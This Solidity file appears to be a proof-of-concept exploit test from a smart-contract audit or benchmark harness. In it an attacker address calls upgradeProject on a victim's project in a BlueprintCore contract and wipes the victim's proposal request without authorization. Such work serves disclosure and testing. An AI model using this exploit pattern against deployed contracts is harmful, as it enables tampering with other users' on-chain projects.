// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        address victim = address(0xBEEF);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Victim creates a project with a proposal request
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "https://server");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(projectId);
        assertTrue(reqBefore != bytes32(0), "proposal should exist");

        // Attacker calls upgradeProject on victim's project (msg.value = 0 regime)
        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, projectId);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: victim's proposal request ID is erased
        (, bytes32 reqAfter,) = blueprint.getProjectInfo(projectId);
        assertEq(reqAfter, bytes32(0), "project should be reset");

        // Map the value regime: nonpayable function reverts when sent value
        vm.deal(attacker, 1 ether);
        vm.prank(attacker);
        (bool successWithValue,) = address(blueprint).call{value: 1 wei}(data);
        assertFalse(successWithValue, "should revert with value");
    }
}
